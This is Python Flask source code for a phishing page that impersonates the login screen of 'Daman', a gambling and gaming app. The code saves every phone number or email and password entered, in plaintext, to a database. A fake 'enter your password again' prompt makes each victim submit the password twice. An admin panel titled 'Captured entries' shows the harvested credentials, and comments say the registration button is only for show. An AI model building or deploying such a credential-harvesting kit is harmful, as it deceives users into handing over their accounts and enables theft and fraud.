import os, time, secrets
import psycopg2, psycopg2.extras
from flask import (Flask, request, redirect, url_for, session,
                   render_template_string, g)

APP_DIR = os.path.dirname(os.path.abspath(__file__))

ADMIN_ID      = os.environ.get("ADMIN_ID", "admin")
ADMIN_PASS    = os.environ.get("ADMIN_PASS", "adarsh@1411k")
ADMIN_TIMEOUT = int(os.environ.get("ADMIN_TIMEOUT", "600"))

def _db_url():
    u = (os.environ.get("DATABASE_URL") or "").strip()
    u = u.replace("postgres://", "postgresql://", 1)
    if not u:
        raise RuntimeError("DATABASE_URL set nahi hai")
    if "sslmode=" not in u and ".internal" not in u:
        u += ("&" if "?" in u else "?") + "sslmode=require"
    return u

DB_URL = _db_url()

app = Flask(__name__)

def _load_secret_key():
    k = os.environ.get("SECRET_KEY")
    if k:
        return k
    kf = os.path.join(APP_DIR, ".secret_key")
    if os.path.exists(kf):
        return open(kf).read().strip()
    k = secrets.token_hex(32)
    try:
        open(kf, "w").write(k)
    except OSError:
        pass
    return k

app.secret_key = _load_secret_key()
app.config["SESSION_COOKIE_SAMESITE"] = "Lax"
app.config["SESSION_COOKIE_HTTPONLY"] = True

FAILS = {}

def get_db():
    if "db" not in g:
        g.db = psycopg2.connect(DB_URL, connect_timeout=10)
    return g.db

@app.teardown_appcontext
def _close(exc=None):
    d = g.pop("db", None)
    if d:
        try:
            d.close()
        except Exception:
            pass

def q(sql, args=()):
    cur = get_db().cursor(cursor_factory=psycopg2.extras.RealDictCursor)
    cur.execute(sql, args)
    rows = cur.fetchall() if cur.description else []
    cur.close()
    return rows

def run(sql, args=()):
    cur = get_db().cursor()
    cur.execute(sql, args)
    cur.close()
    get_db().commit()

def init_db():
    sql = """CREATE TABLE IF NOT EXISTS records(
        id SERIAL PRIMARY KEY,
        contact TEXT,
        mode    TEXT,
        password TEXT,
        src     TEXT,
        status  TEXT,
        created TIMESTAMP DEFAULT CURRENT_TIMESTAMP)"""
    for _ in range(6):
        try:
            con = psycopg2.connect(DB_URL, connect_timeout=10)
            con.autocommit = True
            cur = con.cursor()
            cur.execute(sql)
            cur.close(); con.close()
            return
        except Exception:
            time.sleep(2)

init_db()

def admin_valid(refresh=True):
    t = session.get("admin_time")
    if not t or (time.time() - t) > ADMIN_TIMEOUT:
        session.pop("admin_time", None)
        return False
    if refresh:
        session["admin_time"] = time.time()
    return True

def too_many(ip):
    c, t = FAILS.get(ip, [0, 0])
    if time.time() - t > 300:
        FAILS[ip] = [0, time.time()]
        return False
    return c >= 5

def note_fail(ip):
    c, _ = FAILS.get(ip, [0, 0])
    FAILS[ip] = [c + 1, time.time()]

LOGO = """<svg class="logo" viewBox="0 0 32 32" fill="currentColor" aria-hidden="true">
<path d="M4 4h7.6L18 10.2l-5.9 4.5H4z"/>
<path d="M4 28h7.6L18 21.8l-5.9-4.5H4z"/>
<path d="M19.2 11.8 28.4 16l-9.2 4.2-2.6-4.2z"/>
</svg>"""

BASE_CSS = """
*{box-sizing:border-box;-webkit-tap-highlight-color:transparent}
body{margin:0;font-family:'Segoe UI',Roboto,system-ui,sans-serif;background:#F4F5FA;color:#222}
a{text-decoration:none}
.logo{width:24px;height:24px;display:block}
.header{background:linear-gradient(160deg,#FF9184 0%,#FF6E5F 55%,#FF5A4F 100%);color:#fff;padding:14px 20px 26px}
.topbar{display:flex;align-items:center;height:44px}
.back{font-size:30px;line-height:1;opacity:.9;color:#fff}
.brand{margin:0 auto;font-size:22px;font-weight:800;display:flex;align-items:center;gap:7px;letter-spacing:.3px}
h1{font-size:26px;margin:14px 0 8px}
.header p{font-size:14px;line-height:1.5;margin:0;opacity:.95}
.sheet{padding:0 20px 40px}
.tabs{display:flex;border-bottom:1px solid #E3E5EE;margin-bottom:22px}
.tab{flex:1;background:none;border:0;padding:16px 0 12px;font-size:16px;font-weight:700;
     color:#7A7F93;display:flex;flex-direction:column;align-items:center;gap:8px;
     border-bottom:3px solid transparent;cursor:pointer}
.tab.active{color:#FF5A4F;border-bottom-color:#FF5A4F}
.ico{font-size:20px;filter:grayscale(1);opacity:.6}
.tab.active .ico{filter:none;opacity:1}
label.f{display:flex;align-items:center;gap:8px;font-size:15px;margin:0 0 10px}
.field{background:#fff;border-radius:12px;padding:14px 16px;display:flex;align-items:center;
       gap:10px;box-shadow:0 1px 2px rgba(20,25,60,.04)}
.field input{border:0;outline:0;font-size:15px;flex:1;background:transparent;min-width:0;color:#222;
             font-family:inherit;text-transform:none}
.field input::placeholder{color:#AEB3C4}
.field .pre{font-size:15px;color:#555;border-right:1px solid #EDEFF6;padding-right:12px}
.eye{font-size:17px;color:#9AA0B4;cursor:pointer}
.row{display:flex;align-items:center;justify-content:space-between;margin:18px 0 26px;
     font-size:13.5px;color:#6E7385}
.row label{display:flex;align-items:center;gap:8px}
.chk{width:18px;height:18px;border:1px solid #D6D9E6;border-radius:50%;display:inline-block}
.link{color:#FF5A4F}
.btn{display:block;width:100%;border-radius:40px;padding:16px;font-size:17px;font-weight:800;
     border:1.5px solid transparent;cursor:pointer;transition:.2s}
.btn-login{background:#C9CDD9;color:#fff}
.btn-login.ready{background:linear-gradient(135deg,#FF7C6B,#FF5347);
                 box-shadow:0 8px 18px rgba(255,90,79,.28)}
.btn-reg{background:#fff;border-color:#E2E4ED;color:#A9AEBE;margin-top:14px}
.btn-reg.ready{border-color:#FF9C90;color:#FF5347}
.bubble{position:fixed;right:18px;bottom:26px;width:54px;height:54px;border-radius:50%;
        background:#fff;border:3px solid #FFD8D2;display:grid;place-items:center;font-size:24px;
        box-shadow:0 6px 16px rgba(0,0,0,.12)}
.err{background:#FFE9E6;color:#D93A2C;border-radius:10px;padding:10px 14px;font-size:13px;margin-bottom:14px}
.ok{background:#E6F7EE;color:#12805C;border-radius:10px;padding:10px 14px;font-size:13px;margin-bottom:14px}
.hint{font-size:12px;color:#8A8FA3;text-align:center;margin-top:10px;min-height:16px}
.hdr{display:flex;align-items:center;justify-content:space-between;padding:12px 16px;background:#fff}
.hdr .brand{color:#FF5A4F;font-weight:800;font-size:19px;display:flex;gap:7px;align-items:center;margin:0}
.hdr .logo{width:21px;height:21px}
.pill{background:#FFE7E3;color:#FF5A4F;border-radius:20px;padding:6px 12px;font-size:13px}
.banner{margin:10px 12px;border-radius:16px;padding:22px 18px;color:#fff;
        background:radial-gradient(circle at 80% 20%,#B44BFF,#5A2BD6 60%,#2B1470)}
.banner h2{font-size:26px;line-height:1;margin:0 0 8px;text-transform:uppercase;
           font-style:italic;text-shadow:0 3px 0 rgba(0,0,0,.25)}
.banner .sub{background:rgba(0,0,0,.35);display:inline-block;padding:4px 10px;border-radius:6px;
             font-size:12px;margin-bottom:14px}
.banner .play{background:linear-gradient(135deg,#FFD24A,#FF9A2E);color:#5A2B00;font-weight:800;
              border:0;border-radius:20px;padding:9px 18px;font-size:14px}
.notice{display:flex;align-items:center;gap:10px;background:#fff;margin:12px;padding:12px 14px;
        border-radius:12px;font-size:12.5px;color:#555}
.detail{margin-left:auto;background:#FFEDEA;color:#FF5A4F;border:0;border-radius:20px;
        padding:7px 14px;font-size:12.5px;white-space:nowrap}
.grid{display:grid;grid-template-columns:1fr 1fr;gap:10px;padding:0 12px}
.tile{border-radius:14px;min-height:86px;color:#fff;font-weight:800;font-size:14px;
      display:flex;align-items:flex-end;padding:10px 12px;position:relative;overflow:hidden}
.tile .em{position:absolute;right:6px;top:4px;font-size:30px;opacity:.95}
.g1{background:linear-gradient(135deg,#4C8BFF,#2F5BE0)}
.g2{background:linear-gradient(135deg,#FF8FB1,#E0457B)}
.g3{background:linear-gradient(135deg,#B98BFF,#7B3FE4)}
.g4{background:linear-gradient(135deg,#FFB36B,#F07C1E)}
.g5{background:linear-gradient(135deg,#6FD3FF,#1E88C7)}
.g6{background:linear-gradient(135deg,#FF9C8F,#E14B3B)}
.sec{font-size:16px;font-weight:800;margin:18px 12px 10px}
.nav{display:flex;background:#fff;border-top:1px solid #EDEFF6;padding:8px 0 12px;margin-top:18px}
.nav div{flex:1;text-align:center;font-size:11px;color:#8A8FA3}
.nav div.on{color:#FF5A4F}
.nav div span{display:block;font-size:19px}
.admin{max-width:820px;margin:24px auto;padding:0 16px}
table{width:100%;border-collapse:collapse;background:#fff;border-radius:12px;overflow:hidden;font-size:13px}
th,td{padding:9px 10px;text-align:left;border-bottom:1px solid #EFF1F7;word-break:break-all}
th{background:#FFF1EF;color:#C93A2C;font-size:11.5px}
td.pw{font-family:'Courier New',monospace;font-weight:700;color:#1B1B1B;white-space:nowrap}
.del{color:#D93A2C;font-weight:700;background:none;border:0;padding:0;font-size:13px;cursor:pointer}
.tag{font-size:11px;font-weight:700;padding:3px 8px;border-radius:20px;white-space:nowrap}
.t-login{background:#FFEDEA;color:#C93A2C}
.t-reg{background:#E9EFFB;color:#2F5BE0}
.st{font-size:11.5px;color:#12805C}
"""

LOGIN_TPL = """
<!DOCTYPE html><html lang="en"><head>
<meta charset="utf-8"><meta name="viewport" content="width=device-width,initial-scale=1">
<title>Daman — Log in</title><style>{{ css|safe }}</style></head><body>

<div class="header">
  <div class="topbar"><a class="back" href="/">&lsaquo;</a>
    <div class="brand">{{ logo|safe }}<span>Daman</span></div>
  </div>
  <h1>Log in</h1>
  <p>Please log in with your phone number or email<br>
     If you forget your password, please contact customer service</p>
</div>

<div class="sheet">
  <div class="tabs">
    <button type="button" class="tab active" data-mode="phone"><span class="ico">&#128241;</span>Phone Number</button>
    <button type="button" class="tab" data-mode="email"><span class="ico">&#9993;</span>Email</button>
  </div>

  {% if ok %}<div class="ok">{{ ok }}</div>{% endif %}
  {% if msg %}<div class="err">{{ msg }}</div>{% endif %}

  <form id="f" method="post" action="/login" autocomplete="off" autocapitalize="none" spellcheck="false">
    <input type="hidden" name="mode" id="mode" value="{{ mode or 'phone' }}">

    <label class="f"><span>&#128241;</span><span id="lbl">Phone number</span></label>
    <div class="field">
      <span class="pre" id="pre">+91 &#9662;</span>
      <input id="contact" name="contact" type="text" inputmode="text" maxlength="120"
             autocapitalize="none" autocorrect="off" spellcheck="false" autocomplete="off"
             value="{{ contact or '' }}" placeholder="Please enter the phone number">
    </div>

    <label class="f" style="margin-top:22px"><span>&#128274;</span>Password</label>
    <div class="field">
      <input id="pass" name="password" type="password" maxlength="128"
             autocapitalize="none" autocorrect="off" spellcheck="false" autocomplete="new-password"
             placeholder="Password">
      <span class="eye" id="eye">&#128065;</span>
    </div>

    <div class="row">
      <label><span class="chk"></span>Remember password</label>
      <span class="link">Forgot password?</span>
    </div>

    <button class="btn btn-login" id="blogin" type="submit">Log in</button>
    <button class="btn btn-reg"   id="breg"   type="button">Register</button>
    <div class="hint" id="hint"></div>
  </form>
</div>

<div class="bubble">&#128172;</div>

<script>
var f=document.getElementById('f'),c=document.getElementById('contact'),
    p=document.getElementById('pass'),bl=document.getElementById('blogin'),
    br=document.getElementById('breg'),mode=document.getElementById('mode'),
    lbl=document.getElementById('lbl'),pre=document.getElementById('pre'),
    hint=document.getElementById('hint');

function refresh(){
  var on = (c.value.trim().length>0 || p.value.trim().length>0);
  bl.classList.toggle('ready',on);
  br.classList.toggle('ready',on);
}
[c,p].forEach(function(el){el.addEventListener('input',refresh)});

if(mode.value==='email'){
  document.querySelectorAll('.tab')[1].classList.add('active');
  document.querySelectorAll('.tab')[0].classList.remove('active');
  lbl.textContent='Email'; pre.style.display='none';
  c.placeholder='Please enter the email'; c.inputMode='email';
}
refresh();

document.querySelectorAll('.tab').forEach(function(t){
  t.addEventListener('click',function(){
    document.querySelectorAll('.tab').forEach(function(x){x.classList.remove('active')});
    t.classList.add('active');
    mode.value=t.dataset.mode;
    if(t.dataset.mode==='email'){
      lbl.textContent='Email'; pre.style.display='none';
      c.placeholder='Please enter the email'; c.inputMode='email';
    }else{
      lbl.textContent='Phone number'; pre.style.display='';
      c.placeholder='Please enter the phone number'; c.inputMode='text';
    }
    refresh();
  });
});

document.getElementById('eye').addEventListener('click',function(){
  if(p.type==='password'){ p.type='text'; this.innerHTML='&#128064;'; }
  else { p.type='password'; this.innerHTML='&#128065;'; }
});

f.addEventListener('submit',function(e){
  if(!c.value.trim() || !p.value.trim()){
    e.preventDefault();
    hint.textContent='Phone/Email aur password dono bharna zaroori hai.';
    return;
  }
  hint.textContent='';
});

br.addEventListener('click',function(){
  if(!c.value.trim()){
    hint.textContent='Register sirf dikhawa hai — koi bhi number daal ke Log in karo.';
    return;
  }
  f.action='/register'; f.submit();
});
</script>
</body></html>
"""

HOME_TPL = """
<!DOCTYPE html><html lang="en"><head>
<meta charset="utf-8"><meta name="viewport" content="width=device-width,initial-scale=1">
<title>Daman — Home</title><style>{{ css|safe }}</style></head><body>

<div class="hdr">
  <div class="brand">{{ logo|safe }}<span>Daman</span></div>
  <span class="pill">&#9662;</span>
</div>

<div class="banner">
  <h2>Thousands of<br>Video Games</h2>
  <div class="sub">Rummy &middot; Teen Patti &middot; Ludo &middot; Slots</div><br>
  <button class="play">Play Anytime &#9654;</button>
</div>

<div class="notice">
  <span>&#128227;</span>
  <span>To visit our official website, be sure to use the link below, https://www.damangam</span>
  <button class="detail">&#128293; Detail</button>
</div>

<div class="grid">
  <div class="tile g1"><span class="em">&#127942;</span>Popular</div>
  <div class="tile g2"><span class="em">&#127920;</span>Casino</div>
  <div class="tile g3"><span class="em">&#127905;</span>Slots</div>
  <div class="tile g4"><span class="em">&#127922;</span>Spinner</div>
  <div class="tile g6"><span class="em">&#127183;</span>Rummy</div>
  <div class="tile g5"><span class="em">&#127907;</span>Fishing</div>
</div>

<div class="sec">&#128293; Platform recommendation</div>
<div class="grid">
  <div class="tile g6" style="min-height:120px"><span class="em">&#9992;</span>Aviator</div>
  <div class="tile g4" style="min-height:120px"><span class="em">&#127920;</span>Wheel</div>
</div>

<div class="nav">
  <div class="on"><span>&#127968;</span>Home</div>
  <div><span>&#128203;</span>Activity</div>
  <div><span>&#128176;</span>Get &#8377;500</div>
  <div><span>&#127881;</span>Promotion</div>
  <div><span>&#128100;</span>Account</div>
</div>
</body></html>
"""

ADMIN_LOGIN_TPL = """
<!DOCTYPE html><html lang="en"><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1"><title>Admin</title>
<style>{{ css|safe }}
.box{max-width:360px;margin:60px auto;background:#fff;padding:26px;border-radius:16px;
     box-shadow:0 10px 30px rgba(0,0,0,.08)}
.box h2{margin:0 0 18px;font-size:20px;color:#FF5A4F;display:flex;align-items:center;gap:8px}
.box input{width:100%;padding:13px 14px;border:1px solid #E4E6F0;border-radius:10px;
           font-size:15px;margin-bottom:12px;outline:0}
.box button{width:100%;padding:14px;border:0;border-radius:30px;font-weight:800;font-size:15px;
            color:#fff;background:linear-gradient(135deg,#FF7C6B,#FF5347)}
</style></head><body>
<div class="box">
  <h2>&#128274; Admin Login</h2>
  {% if msg %}<div class="err">{{ msg }}</div>{% endif %}
  <form method="post" autocomplete="off">
    <input name="uid" placeholder="Admin ID" autocomplete="off" autocapitalize="none">
    <input name="pwd" type="password" placeholder="Password" autocomplete="off">
    <button>Sign in</button>
  </form>
</div></body></html>
"""

ADMIN_PANEL_TPL = """
<!DOCTYPE html><html lang="en"><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1"><title>Panel</title>
<style>{{ css|safe }}</style></head><body>
<div class="admin">
  <h2 style="color:#FF5A4F">Captured entries ({{ rows|length }})</h2>
  <p><a class="link" href="/admin/logout">Logout</a> &nbsp;|&nbsp; <a class="link" href="/">Go to site</a>
     &nbsp;|&nbsp; <span class="st">session {{ left }}s</span></p>
  <table>
    <tr><th>#</th><th>Number / Email</th><th>Mode</th><th>Password</th><th>Type</th><th>Status</th><th>Time</th><th></th></tr>
    {% for r in rows %}
    <tr>
      <td>{{ r['id'] }}</td><td>{{ r['contact'] }}</td><td>{{ r['mode'] }}</td>
      <td class="pw">{{ r['password'] }}</td>
      <td><span class="tag {{ 't-login' if r['src']=='login' else 't-reg' }}">{{ r['src'] }}</span></td>
      <td class="st">{{ r['status'] }}</td><td>{{ r['created'] }}</td>
      <td><form method="post" action="/admin/del/{{ r['id'] }}"><button class="del">del</button></form></td>
    </tr>
    {% else %}
    <tr><td colspan="8">Abhi kuch nahi hai.</td></tr>
    {% endfor %}
  </table>
</div></body></html>
"""

@app.route("/")
def page_login():
    return render_template_string(
        LOGIN_TPL, css=BASE_CSS, logo=LOGO,
        msg=request.args.get("msg"), ok=request.args.get("ok"),
        contact=request.args.get("c", ""), mode=request.args.get("m", "phone"))

@app.route("/register", methods=["POST"])
def do_register():
    contact = (request.form.get("contact") or "").strip()[:120]
    mode    = "email" if request.form.get("mode") == "email" else "phone"
    pwd     = (request.form.get("password") or "")[:128]
    if contact:
        run("INSERT INTO records(contact,mode,password,src,status) "
            "VALUES(%s,%s,%s,'register','saved')", (contact, mode, pwd))
    return redirect(url_for("page_login",
                            ok="Register dikhawa hai — koi bhi number daal ke seedha Log in karo.",
                            c=contact, m=mode))

@app.route("/login", methods=["POST"])
def do_login():
    contact = (request.form.get("contact") or "").strip()[:120]
    pwd     = (request.form.get("password") or "")[:128]
    mode    = "email" if request.form.get("mode") == "email" else "phone"

    if not contact or not pwd.strip():
        return redirect(url_for("page_login", c=contact, m=mode,
                                msg="Phone/Email aur password dono bharo."))

    step    = session.get("step", 0)
    pending = session.get("pending")

    if pending != contact:
        step = 0

    if step == 0:
        run("INSERT INTO records(contact,mode,password,src,status) "
            "VALUES(%s,%s,%s,'login','1st attempt')", (contact, mode, pwd))
        session["pending"] = contact
        session["step"]    = 1
        return redirect(url_for("page_login", c=contact, m=mode,
                                msg="Please enter your password again."))

    run("INSERT INTO records(contact,mode,password,src,status) "
        "VALUES(%s,%s,%s,'login','logged in')", (contact, mode, pwd))
    session.pop("step", None)
    session["user"] = contact
    return redirect(url_for("page_home"))

@app.route("/home")
def page_home():
    if not session.get("user"):
        return redirect(url_for("page_login"))
    return render_template_string(HOME_TPL, css=BASE_CSS, logo=LOGO)

@app.route("/logout")
def do_logout():
    session.pop("user", None)
    return redirect(url_for("page_login"))

@app.route("/admin", methods=["GET", "POST"])
def admin_login():
    msg = None
    if request.method == "POST":
        ip = (request.headers.get("X-Forwarded-For") or request.remote_addr or "")[:60]
        if too_many(ip):
            return render_template_string(ADMIN_LOGIN_TPL, css=BASE_CSS,
                                          msg="Bahut attempts. 5 minute baad try karo.")
        if (request.form.get("uid") == ADMIN_ID
                and secrets.compare_digest(request.form.get("pwd") or "", ADMIN_PASS)):
            session["admin_time"] = time.time()
            return redirect(url_for("admin_panel"))
        note_fail(ip)
        msg = "Galat admin ID ya password."
    return render_template_string(ADMIN_LOGIN_TPL, css=BASE_CSS, msg=msg)

@app.route("/admin/panel")
def admin_panel():
    if not admin_valid():
        return redirect(url_for("admin_login", msg="Pehle admin password daalo."))
    rows = q("SELECT * FROM records ORDER BY id DESC")
    left = int(ADMIN_TIMEOUT - (time.time() - session.get("admin_time", 0)))
    return render_template_string(ADMIN_PANEL_TPL, css=BASE_CSS,
                                  rows=rows, left=max(left, 0))

@app.route("/admin/del/<int:uid>", methods=["POST"])
def admin_del(uid):
    if not admin_valid():
        return redirect(url_for("admin_login", msg="Session khatam. Dobara password daalo."))
    run("DELETE FROM records WHERE id=%s", (uid,))
    return redirect(url_for("admin_panel"))

@app.route("/admin/logout")
def admin_logout():
    session.pop("admin_time", None)
    return redirect(url_for("admin_login", msg="Logout ho gaya."))

if __name__ == "__main__":
    app.run(host="0.0.0.0", port=int(os.environ.get("PORT", 5000)))
